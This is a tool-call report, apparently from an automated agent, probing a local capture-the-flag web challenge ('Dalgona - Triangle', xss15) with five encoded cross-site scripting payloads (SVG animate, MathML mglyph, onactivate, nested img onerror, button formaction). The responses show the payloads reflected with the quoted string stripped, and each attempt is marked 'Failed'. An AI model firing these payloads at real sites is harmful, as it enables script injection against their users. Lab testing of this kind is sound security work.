# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-3-3
- **Identifier**: batch_html5_vectors_probe
- **Call ID**: 3Klcwx0rtskmVIU8ZSm5WA9L8sb

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32834
concurrent: 5
delay-seconds: 0
https: auto
max-body-size: 4096
method: GET
paths: |-
    /page?name=%3Csvg%3E%3Canimate+attributeName%3Dxlink%3Ahref+values%3Djavascript%3Aalert%28%27XSS%27%29+begin%3D0s+fill%3Dfreeze%3E
    /page?name=%3Cmath%3E%3Cmtext%3E%3Ctable%3E%3Cmglyph%3E%3Cstyle%3Ealert%28%27XSS%27%29%3C%2Fstyle%3E
    /page?name=%3Cxss+id%3Dx+tabindex%3D1+onactivate%3Dalert%28%27XSS%27%29%3E
    /page?name=%3Cimg+src%3Dx+alt%3D%22%3Cimg+src%3Dy+onerror%3Dalert%28%27XSS%27%29%22%3E
    /page?name=%3Cform+id%3Dx%3E%3Cbutton+form%3Dx+formaction%3Djavascript%3Aalert%28%22XSS%22%29%3E
redirect-times: 3
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 5
[info] Concurrency: 5, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [1/5] /page?name=%3Csvg%3E%3Canimate+attributeName%3Dxlink%3Ahref+values%3Djavascript%3Aalert%28%27XSS%27%29+begin%3D0s+fill%3Dfreeze%3E -> Status: 200, Size: 986 bytes
[info] [4/5] /page?name=%3Cimg+src%3Dx+alt%3D%22%3Cimg+src%3Dy+onerror%3Dalert%28%27XSS%27%29%22%3E -> Status: 200, Size: 944 bytes
[info] [2/5] /page?name=%3Cmath%3E%3Cmtext%3E%3Ctable%3E%3Cmglyph%3E%3Cstyle%3Ealert%28%27XSS%27%29%3C%2Fstyle%3E -> Status: 200, Size: 950 bytes
[info] [5/5] /page?name=%3Cform+id%3Dx%3E%3Cbutton+form%3Dx+formaction%3Djavascript%3Aalert%28%22XSS%22%29%3E -> Status: 200, Size: 956 bytes
[info] [3/5] /page?name=%3Cxss+id%3Dx+tabindex%3D1+onactivate%3Dalert%28%27XSS%27%29%3E -> Status: 200, Size: 940 bytes
[info] === Batch Request Summary ===
[info] Total: 5, Success: 5, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-3426279841.txt
[info] === Batch HTTP Request Results ===
Total Requests: 5
Successful: 5
Filtered: 0
Errors: 0

--- Request #1 ---
Path: /page?name=%3Csvg%3E%3Canimate+attributeName%3Dxlink%3Ahref+values%3Djavascript%3Aalert%28%27XSS%27%29+begin%3D0s+fill%3Dfreeze%3E
Status: 200
Size: 986 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 10 Dec 2026 07:30:38 GMT
Content-Length: 986


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss15.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." value="<svg><animate attributeName=xlink:href values=javascript:alert() begin=0s fill=freeze>">
                </form>
            </div>
        </div>
    </html>


--- Request #4 ---
Path: /page?name=%3Cimg+src%3Dx+alt%3D%22%3Cimg+src%3Dy+onerror%3Dalert%28%27XSS%27%29%22%3E
Status: 200
Size: 944 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 10 Dec 2026 07:30:38 GMT
Content-Length: 944


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss15.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." value="<img src=x alt="<img src=y onerror=alert()">">
                </form>
            </div>
        </div>
    </html>


--- Request #2 ---
Path: /page?name=%3Cmath%3E%3Cmtext%3E%3Ctable%3E%3Cmglyph%3E%3Cstyle%3Ealert%28%27XSS%27%29%3C%2Fstyle%3E
Status: 200
Size: 950 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 10 Dec 2026 07:30:38 GMT
Content-Length: 950


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss15.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." value="<math><mtext><table><mglyph><style>alert()</style>">
                </form>
            </div>
        </div>
    </html>


--- Request #5 ---
Path: /page?name=%3Cform+id%3Dx%3E%3Cbutton+form%3Dx+formaction%3Djavascript%3Aalert%28%22XSS%22%29%3E
Status: 200
Size: 956 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 10 Dec 2026 07:30:38 GMT
Content-Length: 956


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss15.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." value="<form id=x><button form=x formaction=javascript:alert()>">
                </form>
            </div>
        </div>
    </html>


--- Request #3 ---
Path: /page?name=%3Cxss+id%3Dx+tabindex%3D1+onactivate%3Dalert%28%27XSS%27%29%3E
Status: 200
Size: 940 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 10 Dec 2026 07:30:38 GMT
Content-Length: 940


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss15.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." value="<xss id=x tabindex=1 onactivate=alert()>">
                </form>
            </div>
        </div>
    </html>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 1      /page?name=%3Csvg%3E%3Canimate+attributeName%...   200      986       
[info] 4      /page?name=%3Cimg+src%3Dx+alt%3D%22%3Cimg+src...   200      944       
[info] 2      /page?name=%3Cmath%3E%3Cmtext%3E%3Ctable%3E%3...   200      950       
[info] 5      /page?name=%3Cform+id%3Dx%3E%3Cbutton+form%3D...   200      956       
[info] 3      /page?name=%3Cxss+id%3Dx+tabindex%3D1+onactiv...   200      940       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
